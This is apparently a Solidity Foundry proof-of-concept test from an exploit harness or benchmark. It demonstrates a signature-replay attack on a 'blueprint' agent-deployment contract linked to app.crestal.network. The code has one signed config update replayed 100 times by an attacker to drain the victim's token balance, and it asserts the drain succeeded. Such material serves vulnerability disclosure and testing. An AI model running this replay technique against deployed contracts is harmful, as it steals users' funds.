// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L02_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant UPDATE_FEE = 1e16; // 0.01 token per replay
    uint256 private constant REPLAYS = 100;
    string private constant UPDATED_CONFIG = "updated-config";

    function exploit() internal override {
        address alice = vm.addr(ALICE_PK);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();
        mockToken.mint(alice, 1000e18);

        (bytes32 pid, bytes32 reqId) = _createDeployment(alice);
        bytes memory sig = _signUpdate(alice, pid);

        uint256 beforeBal = mockToken.balanceOf(alice);
        _replay(bob, pid, reqId, sig);

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(afterBal, beforeBal - UPDATE_FEE * REPLAYS, "signature replay did not drain victim");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_FEE);
    }

    function _createDeployment(address alice) private returns (bytes32 pid, bytes32 reqId) {
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        pid = keccak256(abi.encode(alice, "dust-replay-project"));
        reqId = blueprint.createAgentWithToken(
            pid,
            "proposal",
            workerAddress,
            "server",
            address(mockToken)
        );
        vm.stopPrank();
    }

    function _signUpdate(address alice, bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED_CONFIG, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(address bob, bytes32 pid, bytes32 reqId, bytes memory sig) private {
        vm.startPrank(bob);
        for (uint256 i = 0; i < REPLAYS; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken),
                pid,
                reqId,
                UPDATED_CONFIG,
                sig
            );
        }
        vm.stopPrank();
    }
}
